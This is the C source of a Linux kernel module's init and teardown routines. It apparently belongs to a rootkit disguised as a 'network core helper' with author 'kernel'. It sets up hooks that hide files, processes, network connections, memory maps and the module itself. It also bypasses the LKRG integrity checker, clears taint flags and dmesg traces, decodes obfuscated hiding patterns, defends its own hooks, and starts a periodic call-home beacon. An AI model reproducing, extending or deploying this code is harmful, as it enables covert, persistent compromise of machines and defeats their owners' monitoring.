#include "include/core.h"
#include "include/hidden_inodes.h"
#include "include/hidden_pids.h"
#include "include/reset_tainted.h"
#include "include/hiding_directory.h"
#include "include/hiding_stat.h"
#include "include/hiding_tcp.h"
#include "include/hooks_write.h"
#include "include/clear_taint_dmesg.h"
#include "include/hiding_chdir.h"
#include "include/hiding_readlink.h"
#include "include/hiding_maps.h"
#include "include/hide_module.h"
#include "include/open.h"
#include "include/bpf_hook.h"
#include "include/icmp.h"
#include "include/trace.h"
#include "include/audit.h"
#include "include/task.h"
#include "include/lkrg_bypass.h"
#include "include/sysrq_hook.h"
#include "include/pid_probes.h"
#include "include/selfdefense.h"
#include "include/mem_hide.h"
#include "include/hiding_notify.h"
#include "include/beacon.h"
#include "include/hiding_directory_def.h"
#include "include/boot_camouflage.h"

static void sd_snapshot_all(void)
{
    sd_protect_symbol("__x64_sys_getdents");
    sd_protect_symbol("__x64_sys_getdents64");

    sd_protect_symbol("__x64_sys_stat");
    sd_protect_symbol("__x64_sys_lstat");
    sd_protect_symbol("__x64_sys_newstat");
    sd_protect_symbol("__x64_sys_newlstat");
    sd_protect_symbol("__x64_sys_statx");
    sd_protect_symbol("__x64_sys_newfstatat");
    sd_protect_symbol("__x64_sys_getpriority");

    sd_protect_symbol("__x64_sys_openat");

    sd_protect_symbol("__x64_sys_readlinkat");
    sd_protect_symbol("__x64_sys_readlink");

    sd_protect_symbol("__x64_sys_chdir");

    sd_protect_symbol("__x64_sys_read");
    sd_protect_symbol("__x64_sys_pread64");
    sd_protect_symbol("__x64_sys_readv");
    sd_protect_symbol("__x64_sys_preadv");
    sd_protect_symbol("do_syslog");
    sd_protect_symbol("sched_debug_show");

    sd_protect_symbol("__x64_sys_write");
    sd_protect_symbol("__x64_sys_writev");
    sd_protect_symbol("__x64_sys_pwrite64");
    sd_protect_symbol("__x64_sys_pwritev");
    sd_protect_symbol("__x64_sys_pwritev2");
    sd_protect_symbol("__x64_sys_sendfile");
    sd_protect_symbol("__x64_sys_sendfile64");
    sd_protect_symbol("__x64_sys_copy_file_range");
    sd_protect_symbol("__x64_sys_splice");
    sd_protect_symbol("__x64_sys_vmsplice");
    sd_protect_symbol("__x64_sys_tee");
    sd_protect_symbol("__x64_sys_io_uring_enter");

    sd_protect_symbol("__x64_sys_kill");
    sd_protect_symbol("__x64_sys_getsid");
    sd_protect_symbol("__x64_sys_getpgid");
    sd_protect_symbol("__x64_sys_getpgrp");
    sd_protect_symbol("__x64_sys_sched_getaffinity");
    sd_protect_symbol("__x64_sys_sched_getparam");
    sd_protect_symbol("__x64_sys_sched_getscheduler");
    sd_protect_symbol("__x64_sys_sched_rr_get_interval");
    sd_protect_symbol("__x64_sys_sysinfo");
    sd_protect_symbol("__x64_sys_pidfd_open");
    sd_protect_symbol("__x64_sys_tkill");
    sd_protect_symbol("__x64_sys_tgkill");
    sd_protect_symbol("__x64_sys_rt_sigqueueinfo");
    sd_protect_symbol("__x64_sys_rt_tgsigqueueinfo");
    sd_protect_symbol("__x64_sys_prlimit64");
    sd_protect_symbol("__x64_sys_setpriority");
    sd_protect_symbol("__x64_sys_sched_setaffinity");
    sd_protect_symbol("__x64_sys_sched_setscheduler");
    sd_protect_symbol("__x64_sys_sched_setparam");
    sd_protect_symbol("__x64_sys_sched_setattr");
    sd_protect_symbol("__x64_sys_setpgid");
    sd_protect_symbol("__x64_sys_ptrace");
    sd_protect_symbol("__x64_sys_process_vm_readv");
    sd_protect_symbol("__x64_sys_process_vm_writev");
    sd_protect_symbol("__x64_sys_kcmp");
    sd_protect_symbol("__x64_sys_migrate_pages");
    sd_protect_symbol("__x64_sys_move_pages");
    sd_protect_symbol("__ia32_sys_kill");
    sd_protect_symbol("__ia32_sys_getpgid");
    sd_protect_symbol("__ia32_sys_getpgrp");
    sd_protect_symbol("__ia32_sys_getsid");
    sd_protect_symbol("__ia32_sys_pidfd_open");
    sd_protect_symbol("__ia32_sys_sched_getaffinity");
    sd_protect_symbol("__ia32_sys_sched_getparam");
    sd_protect_symbol("__ia32_sys_sched_getscheduler");
    sd_protect_symbol("__ia32_sys_sched_rr_get_interval");
    sd_protect_symbol("__ia32_sys_sysinfo");
    sd_protect_symbol("__ia32_sys_tkill");
    sd_protect_symbol("__ia32_sys_tgkill");
    sd_protect_symbol("__ia32_sys_rt_sigqueueinfo");
    sd_protect_symbol("__ia32_sys_rt_tgsigqueueinfo");
    sd_protect_symbol("__ia32_sys_prlimit64");
    sd_protect_symbol("__ia32_sys_setpriority");
    sd_protect_symbol("__ia32_sys_sched_setaffinity");
    sd_protect_symbol("__ia32_sys_sched_setscheduler");
    sd_protect_symbol("__ia32_sys_sched_setparam");
    sd_protect_symbol("__ia32_sys_sched_setattr");
    sd_protect_symbol("__ia32_sys_setpgid");
    sd_protect_symbol("__ia32_sys_ptrace");
    sd_protect_symbol("__ia32_sys_process_vm_readv");
    sd_protect_symbol("__ia32_sys_process_vm_writev");
    sd_protect_symbol("__ia32_sys_kcmp");
    sd_protect_symbol("__ia32_sys_migrate_pages");
    sd_protect_symbol("__ia32_sys_move_pages");
    sd_protect_symbol("__ia32_compat_sys_ptrace");
    sd_protect_symbol("__ia32_compat_sys_rt_sigqueueinfo");
    sd_protect_symbol("__ia32_compat_sys_rt_tgsigqueueinfo");
    sd_protect_symbol("__ia32_compat_sys_sched_getaffinity");
    sd_protect_symbol("__ia32_sys_sched_rr_get_interval_time32");
    sd_protect_symbol("__ia32_compat_sys_sched_setaffinity");
    sd_protect_symbol("__ia32_compat_sys_sysinfo");

    sd_protect_symbol("tcp4_seq_show");
    sd_protect_symbol("tcp6_seq_show");
    sd_protect_symbol("udp4_seq_show");
    sd_protect_symbol("udp6_seq_show");
    sd_protect_symbol("tpacket_rcv");

    sd_protect_symbol("__x64_sys_recvmsg");
    sd_protect_symbol("__x64_sys_recvfrom");
    sd_protect_symbol("netlink_unicast");
    sd_protect_symbol("audit_log_start");

    sd_protect_symbol("__x64_sys_bpf");
    sd_protect_symbol("bpf_iter_run_prog");
    sd_protect_symbol("bpf_seq_write");
    sd_protect_symbol("bpf_seq_printf");
    sd_protect_symbol("bpf_ringbuf_output");
    sd_protect_symbol("bpf_ringbuf_reserve");
    sd_protect_symbol("bpf_ringbuf_submit");
    sd_protect_symbol("bpf_map_lookup_elem");
    sd_protect_symbol("bpf_map_update_elem");
    sd_protect_symbol("array_map_update_elem");
    sd_protect_symbol("perf_event_output");
    sd_protect_symbol("perf_trace_run_bpf_submit");
    sd_protect_symbol("__bpf_prog_run");
    sd_protect_symbol("__ia32_sys_bpf");

    sd_protect_symbol("icmp_rcv");

    sd_protect_symbol("taskstats_user_cmd");

    sd_protect_symbol("__x64_sys_access");
    sd_protect_symbol("__x64_sys_faccessat");
    sd_protect_symbol("__x64_sys_faccessat2");

    sd_protect_symbol("__ia32_sys_read");
    sd_protect_symbol("__ia32_sys_write");
    sd_protect_symbol("__ia32_sys_getdents");
    sd_protect_symbol("__ia32_sys_getdents64");
    sd_protect_symbol("__ia32_sys_pwrite64");
    sd_protect_symbol("__ia32_compat_sys_pwrite64");
    sd_protect_symbol("__x64_sys_ia32_pwrite64");

    sd_protect_symbol("fsnotify");
}

/* Every init step is a slot in a fixed order; `stage` counts the completed
 * slots and a failure unwinds them in reverse. Without this, module_init
 * returning non-zero makes do_init_module() jump to fail: and call
 * free_module(), which unmaps MOD_TEXT — any ftrace_ops already registered
 * (lkrg_bypass, the selfdefense bootstrap and core hooks) stays linked in
 * ftrace_ops_list with ops->func pointing into the unmapped image. The error
 * itself is accumulated as before (any failing step still fails the load);
 * the addition is the rollback. Keep this unwinding block in sync with
 * nch_exit(). */
#define NCH_STAGE_MAX 23

static int __init nch_init(void)
{
    int ret = 0;
    int stage = 0;

    /* v6 F3.1: record our text range FIRST — nch_self() must be correct
     * before any ftrace hook (lkrg_bypass, selfdefense) is installed. */
    sd_init_self_range();

    /* Decode XOR-obfuscated hidden patterns before any hiding hook. */
    nch_decode_patterns();
    /* Mask the in-memory pid tables before anything can be hidden. */
    nch_pid_mask_init();

#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    /* v8.6 (P5): pre-4.17 kprobe backend — resolve current_kprobe +
     * __per_cpu_offset (unexported) before any fh_install_* runs. */
    nch_kprobe_backend_init();
#endif
    /* register_kprobe snapshot happens inside sd_bootstrap_kprobe_hook
     * (direct addr — resolve_sym can't run before the bootstrap hook). */

#ifndef SELFDEF_OFF
# if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    /* v8.12: IPMODIFY on register_kprobe may fail on 6.8+
     * (CALL_DEPTH_TRACKING/lockdown). Non-fatal — module still hides. */
    if (sd_bootstrap_kprobe_hook())
        pr_warn("net: bootstrap hook skip (IPMODIFY unavail)\n");
# endif
#endif
    stage = 1;

#ifndef LKRG_OFF
    ret |= lkrg_bypass_init();
    if (ret) goto fail;
#endif
    stage = 2;

    sd_snapshot_all();

#ifndef SELFDEF_OFF
    ret |= selfdefense_init();
    if (ret) goto fail;
#endif
    stage = 3;

#ifndef CORE_MIN
    ret |= reset_tainted_init();
    if (ret) goto fail;
#endif
    stage = 4;
#ifndef CORE_MIN
    ret |= hiding_open_init();
    if (ret) goto fail;
    ret |= nch_hidden_ino_init();
    ret |= nch_locks_filter_init();
    if (ret) goto fail;
    ret |= nch_fdinfo_filter_init();
    if (ret) goto fail;
    ret |= nch_prctl_hide_init();
    if (ret) goto fail;
#endif
    stage = 5;
#ifndef CORE_MIN
    ret |= boot_camouflage_init();
    if (ret) goto fail;
#endif
    stage = 6;
#ifndef CORE_MIN
    ret |= hiding_directory_init();
    if (ret) goto fail;
#endif
    stage = 7;
#ifndef CORE_MIN
#ifndef HIDSTAT_OFF
    ret |= hiding_stat_init();
    if (ret) goto fail;
#endif
#endif
    stage = 8;
#ifndef CORE_MIN
#ifndef HIDTCP_OFF
    ret |= hiding_tcp_init();
    if (ret) goto fail;
#endif
#endif
    stage = 9;
#ifndef CTD_OFF
    ret |= clear_taint_dmesg_init();
    if (ret) goto fail;
#endif
    stage = 10;
#ifndef CORE_MIN
    ret |= hooks_write_init();
    if (ret) goto fail;
#endif
    stage = 11;
#ifndef CORE_MIN
    ret |= hiding_chdir_init();
    if (ret) goto fail;
#endif
    stage = 12;
#ifndef CORE_MIN
    ret |= hiding_readlink_init();
    if (ret) goto fail;
#endif
    stage = 13;
#ifndef CORE_MIN
    ret |= hiding_maps_init();
    if (ret) goto fail;
#endif
    stage = 14;
#ifndef CORE_MIN
    ret |= bpf_hook_init();
    if (ret) goto fail;
#endif
    stage = 15;
#ifndef CORE_MIN
    ret |= hiding_icmp_init();
    if (ret) goto fail;
#endif
    stage = 16;
#ifndef CORE_MIN
    ret |= trace_pid_init();
    if (ret) goto fail;
#endif
    stage = 17;
#ifndef CORE_MIN
    ret |= hooking_audit_init();
    if (ret) goto fail;
#endif
    stage = 18;
#ifndef CORE_MIN
    ret |= taskstats_hook_init();
    if (ret) goto fail;
#endif
    stage = 19;
#ifndef MEMHIDE_OFF
    ret |= mem_hide_init();
    if (ret) goto fail;
#endif
    stage = 20;
#ifndef CORE_MIN
    ret |= hiding_notify_init();
    if (ret) goto fail;
#endif
    stage = 21;

    /* Beacon: autonomous periodic call-home without ICMP trigger.
     * Non-fatal — failure here does not abort module load. */
    beacon_init();
    stage = 22;

#ifndef CORE_MIN
    ret |= sysrq_hook_init();
    if (ret) goto fail;
#endif
    stage = 23;
#ifndef CORE_MIN
    ret |= pid_probes_init();
    if (ret) goto fail;
#endif
    stage = NCH_STAGE_MAX;

    /* R8 fix: set nch_mod_kobj NOW so hook_kobject_uevent_env suppresses
     * the KOBJ_ADD that do_init_module fires synchronously after nch_init()
     * returns — before the +20ms deferred work runs. KOBJ_REMOVE is then
     * also suppressed (fires inside kobject_del in module_hide_current). */
    WRITE_ONCE(nch_mod_kobj, &THIS_MODULE->mkobj.kobj);
    module_hide_current_deferred();
    /* v8.6 (3.10 crash fix): kprobe pre_handlers now pass through
     * until this point — installing probes on __module_address etc.
     * fired inside our own init path otherwise. */
#if LINUX_VERSION_CODE < KERNEL_VERSION(4,17,0)
    atomic_set(&nch_kp_init_done, 1);
#endif

    return 0;

fail:
    pr_warn("net: init err (%d/%d)\n", stage, ret);
#ifndef SELFDEF_OFF
    if (stage >= 2)
        selfdefense_exit();
# if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
    else if (stage >= 1)
        sd_bootstrap_kprobe_unhook();
# endif
#endif
#ifndef CORE_MIN
    if (stage >= 23)
        pid_probes_exit();
    if (stage >= 22)
        sysrq_hook_exit();
#endif
    /* beacon kthread if started (non-fatal, stage 21) */
    beacon_exit();

#ifndef CORE_MIN
    if (stage >= 20)
        hiding_notify_exit();
#endif
#ifndef MEMHIDE_OFF
    if (stage >= 19)
        mem_hide_exit();
#endif
#ifndef CORE_MIN
    if (stage >= 18)
        taskstats_hook_exit();
    if (stage >= 17)
        hooking_audit_exit();
    if (stage >= 16)
        trace_pid_cleanup();
    if (stage >= 15)
        hiding_icmp_exit();
    if (stage >= 14)
        bpf_hook_exit();
    if (stage >= 12)
        hiding_readlink_exit();
    if (stage >= 13)
        hiding_maps_exit();
    if (stage >= 11)
        hiding_chdir_exit();
    if (stage >= 10)
        hooks_write_exit();
#endif
#ifndef CTD_OFF
    if (stage >= 9)
        clear_taint_dmesg_exit();
#endif
#ifndef CORE_MIN
#ifndef HIDTCP_OFF
    if (stage >= 8)
        hiding_tcp_exit();
#endif
#endif
#ifndef CORE_MIN
#ifndef HIDSTAT_OFF
    if (stage >= 7)
        hiding_stat_exit();
#endif
#endif
#ifndef CORE_MIN
    if (stage >= 6)
        hiding_directory_exit();
    if (stage >= 5)
        boot_camouflage_exit();
    if (stage >= 4) {
        hiding_open_exit();
        nch_fdinfo_filter_exit();
        nch_prctl_hide_exit();
        nch_locks_filter_exit();
        nch_hidden_ino_exit();
    }
    if (stage >= 3)
        reset_tainted_exit();
#endif
#ifndef LKRG_OFF
    if (stage >= 1)
        lkrg_bypass_exit();
#endif
    return ret;
}

static void __exit nch_exit(void)
{
    /* v7 (6.1 fix): every init step below is optional behind a switch, so
     * the teardown MUST use the same guards. Without them, e.g.
     * selfdefense_exit() unregistered a bootstrap ftrace_ops that was never
     * registered (func_hash == NULL) and oopsed the rmmod path. */
    module_hide_cancel_deferred();
#ifndef SELFDEF_OFF
    /* v8.6 (F1/SD-2): selfdefense FIRST. Its copy_from_kernel_nofault
     * hook must be dead BEFORE any other ftrace hook is unregistered —
     * unregister_ftrace_function is itself an ftrace rec transition
     * that reads sites via copy_from_kernel_nofault; with the snapshot
     * hook still live it would memcmp against stale bytes and
     * ftrace_bug -> ftrace_kill the host on rmmod. */
    selfdefense_exit();
#endif
#ifndef MEMHIDE_OFF
    mem_hide_exit();
#endif
#ifndef CORE_MIN
    pid_probes_exit();
    sysrq_hook_exit();
#endif
    /* Beacon: stop kthread first so it doesn't fire during teardown */
    beacon_exit();

#ifndef CORE_MIN
    hiding_notify_exit();
#endif
#ifndef CORE_MIN
    taskstats_hook_exit();
#endif
#ifndef CORE_MIN
    hooking_audit_exit();
#endif
#ifndef CORE_MIN
    trace_pid_cleanup();
#endif
#ifndef CORE_MIN
    hiding_icmp_exit();
#endif
#ifndef CORE_MIN
    bpf_hook_exit();
#endif
#ifndef CORE_MIN
    hiding_readlink_exit();
#endif
#ifndef CORE_MIN
    hiding_maps_exit();
#endif
#ifndef CORE_MIN
    hiding_chdir_exit();
#endif
#ifndef CORE_MIN
    hooks_write_exit();
#endif
#ifndef CTD_OFF
    clear_taint_dmesg_exit();
#endif
#ifndef CORE_MIN
#ifndef HIDTCP_OFF
    hiding_tcp_exit();
#endif
#endif
#ifndef CORE_MIN
#ifndef HIDSTAT_OFF
    hiding_stat_exit();
#endif
#endif
#ifndef CORE_MIN
    hiding_directory_exit();
#endif
#ifndef CORE_MIN
    boot_camouflage_exit();
#endif
#ifndef CORE_MIN
    hiding_open_exit();
    nch_fdinfo_filter_exit();
    nch_prctl_hide_exit();
    nch_locks_filter_exit();
    nch_hidden_ino_exit();
#endif
#ifndef CORE_MIN
    reset_tainted_exit();
#endif
/* selfdefense_exit moved to the top of nch_exit (v8.6 F1/SD-2) */
#ifndef LKRG_OFF
    lkrg_bypass_exit();
#endif
}

module_init(nch_init); // internal name, module file name is what matters;
module_exit(nch_exit); // internal name, module file name is what matters;
MODULE_LICENSE("GPL");
MODULE_AUTHOR("kernel");
MODULE_DESCRIPTION("network core helper");
